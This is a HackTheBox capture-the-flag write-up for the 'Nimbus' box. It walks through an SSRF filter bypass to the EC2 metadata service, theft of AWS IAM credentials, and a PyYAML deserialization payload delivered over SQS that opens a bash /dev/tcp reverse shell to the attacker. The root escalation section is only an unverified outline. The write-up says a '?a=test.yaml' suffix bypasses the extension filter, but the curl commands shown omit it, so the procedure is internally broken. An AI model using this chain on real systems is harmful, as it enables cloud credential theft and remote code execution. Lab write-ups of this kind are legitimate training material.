# Nimbus — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Hard-red)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Category](https://img.shields.io/badge/Category-Cloud%20%7C%20SSRF%20%7C%20AWS%20%7C%20Deserialization-red)
![Status](https://img.shields.io/badge/Status-In%20Progress-yellow)

---

## Overview

Nimbus is a **Hard** Linux box from Season 11, built around a cloud-themed internal job scheduler. It simulates an AWS environment using a local emulator (`floci`) fronted by an IAM-enforcing proxy. The initial access path is a textbook cloud-native exploit chain:

```
Unauthenticated SSRF in /jobs/preview (decimal/octal IP bypass)
  └─► EC2 Instance Metadata Service (IMDS) → temporary AWS credentials for nimbus-web-role
        └─► SQS queue (nimbus-jobs) → unsafe PyYAML deserialization in the worker
              └─► Reverse shell as worker inside a container → user flag
                    └─► Privilege Escalation → root  ← (In Progress)
```

> **Note:** This writeup stops at the **User Flag**. Privilege Escalation / Root Flag is documented separately and marked as **In Progress** below.

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"        # victim host
export HOST="nimbus.htb"
export AWS_HOST="aws.nimbus.htb"
export LHOST="<LHOST>"                # attacker host (tun0)
export LPORT="4444"                   # reverse shell port
```

---

## 1. Recon

```bash
nmap -sV -sC -p- -T4 "$TARGET_IP"
```

Two ports are open:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://nimbus.htb/
```

- **SSH** on 22
- **HTTP** on 80, redirecting to `http://nimbus.htb/`

The redirect leaks the hostname. Add it:

```bash
echo "$TARGET_IP $HOST" | sudo tee -a /etc/hosts
```

---

## 2. Web Enumeration

Browsing `http://nimbus.htb/` reveals an internal job scheduler called **Nimbus**. The `/jobs` page has a **YAML job submission form** that is **unauthenticated** — a banner notes that SSO is disabled during an Okta migration.

### 2.1 — Health Endpoint

```bash
curl -s http://$HOST/api/v1/health | python3 -m json.tool
```

```json
{
  "services": {
    "queue":     {"endpoint": "http://aws.nimbus.htb", "status": "ok"},
    "scheduler": {"endpoint": "http://aws.nimbus.htb", "status": "ok"},
    "storage":   {"endpoint": "http://aws.nimbus.htb", "status": "ok"}
  },
  "status": "healthy",
  "version": "1.4.2"
}
```

All backend services route through **`aws.nimbus.htb`** — a local AWS emulator.

### 2.2 — Virtual Host Discovery

```bash
ffuf -u "http://$TARGET_IP/" \
  -H "Host: FUZZ.$HOST" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -mc all -fc 301
```

```text
aws [Status: 403, Size: 305]
```

Add the vhost:

```bash
echo "$TARGET_IP $AWS_HOST" | sudo tee -a /etc/hosts
```

Curling `http://aws.nimbus.htb` returns a **403** with an AWS STS XML error body containing `InvalidClientTokenId`. This is a **local AWS emulator behind an IAM enforcement proxy**.

---

## 3. Initial Access — SSRF to IMDS

### 3.1 — The Vulnerable Endpoint

The `/jobs/preview` endpoint accepts a `url` parameter and fetches the target server-side to render a YAML preview.

It enforces **two filters**:

1. The URL must end in `.yaml` or `.yml`.
2. Internal IPs and hostnames are blocked.

### 3.2 — Bypassing Both Filters

**IP filter bypass** — express `169.254.169.254` as a decimal integer:

```text
2852039166
```

This resolves to the same address but is not caught by the string blocklist.

**Extension filter bypass** — append `?a=test.yaml` as a query parameter:

```bash
curl "http://$HOST/jobs/preview?url=http://2852039166/latest/meta-data/iam/security-credentials/"
```

The `.yaml` check is satisfied by the query string, while the upstream server ignores it.

### 3.3 — Stealing AWS Credentials

Query the IMDS for the available IAM role:

```bash
curl "http://$HOST/jobs/preview?url=http://2852039166/latest/meta-data/iam/security-credentials/"
```

This returns the role name — **`nimbus-web-role`**.

Then dump its credentials:

```bash
curl "http://$HOST/jobs/preview?url=http://2852039166/latest/meta-data/iam/security-credentials/nimbus-web-role"
```

The response contains temporary AWS credentials (`AccessKeyId`, `SecretAccessKey`, `Token`) for the **`nimbus-web-role`** IAM role.

Export them:

```bash
export AWS_ACCESS_KEY_ID="<AccessKeyId>"
export AWS_SECRET_ACCESS_KEY="<SecretAccessKey>"
export AWS_SESSION_TOKEN="<Token>"
```

---

## 4. SQS Queue → Worker RCE

With the stolen credentials, enumerate the SQS service behind `aws.nimbus.htb`:

```bash
aws --endpoint-url http://$AWS_HOST sqs list-queues
```

```text
http://aws.nimbus.htb/000000000000/nimbus-jobs
```

The **`nimbus-jobs`** queue is accessible.

### 4.1 — Unsafe PyYAML Deserialization

The worker service continuously polls this queue and processes messages using **`yaml.load()`** — without a safe loader.

This is the classic **PyYAML deserialization RCE** pattern: a malicious YAML payload can instantiate arbitrary Python objects, including `os.system` calls.

### 4.2 — Crafting the Payload

A working payload uses the `!!python/object/apply` tag to invoke `os.system`:

```yaml
!!python/object/apply:os.system
- "bash -c 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1'"
```

Send it to the queue:

```bash
aws --endpoint-url http://$AWS_HOST sqs send-message \
  --queue-url http://aws.nimbus.htb/000000000000/nimbus-jobs \
  --message-body "$(cat payload.yaml)"
```

Start a listener first:

```bash
nc -nvlp "$LPORT"
```

> The worker deserializes the YAML and executes the embedded command, giving a reverse shell inside the worker container.

---

## 5. User Flag

Stabilize the shell and grab the flag:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

```bash
cat ~/user.txt
```

```text
<USER_FLAG>
```

---

## 6. Privilege Escalation — Root Flag

> 🚧 **In Progress** — this section is currently under study and not yet fully documented.
>
> **Expected path (not fully verified yet):**
>
> - Abuse CodeBuild / CloudFormation permissions to reach a privileged container
> - Container escape via `modprobe` + `hostPath` / `privileged: true`
> - Land on host root and read `/root/root.txt`
>
> This section will be updated once all steps are fully verified.

```text
<ROOT_FLAG>
```

---


> 🚧 **In Progress** — Privilege Escalation / Root Flag section is currently under study.
